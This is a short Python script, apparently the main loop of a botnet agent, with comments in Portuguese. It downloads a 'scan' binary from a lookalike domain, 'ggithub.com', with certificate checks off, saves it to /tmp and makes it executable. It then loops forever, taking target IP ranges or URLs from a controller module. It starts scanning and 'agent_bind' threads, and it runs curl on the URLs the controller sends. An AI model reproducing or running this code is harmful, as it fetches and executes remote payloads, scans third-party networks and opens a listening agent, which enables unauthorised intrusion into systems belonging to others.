import requests
import os , subprocess , time, threading

from recv import  agent_bind
from bot import bot
from scan import execute_scan

from proc import proc



url_scan='https://ggithub.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'







print('abaixando scann ..... ')



try:

 scan_byte = requests.get(url_scan, timeout=10, verify=False)
 sb = open('/tmp/scan', 'wb')
 sb.write(scan_byte.content)
 sb.close()  #close fd
 os.chmod('/tmp/scan', 777)
 print('pegando a url onde eu vo abaixa os range de ips para o scan consumir')
 
 while(1):






  url_cidr =  bot()  #url and range exclusivo do bot que ta pegando na hora
  if '/'   in url_cidr:

#url_cidr in format ip/cidr

    print('recv by ip/cidr not url')
    r = open('/tmp/range.txt', 'w')
    r.write(url_cidr + '\n')
    r.close()

    
    t1 = threading.Thread(target=execute_scan)
    t2 = threading.Thread(target=agent_bind)
    t1.start()
    t2.start()

    continue
    


  r = os.system(f"curl -L -k {url_cidr}")
  
 



  time.sleep(5)  #sleep to next round

except Exception as e:


    while(1):

     continue
  
 


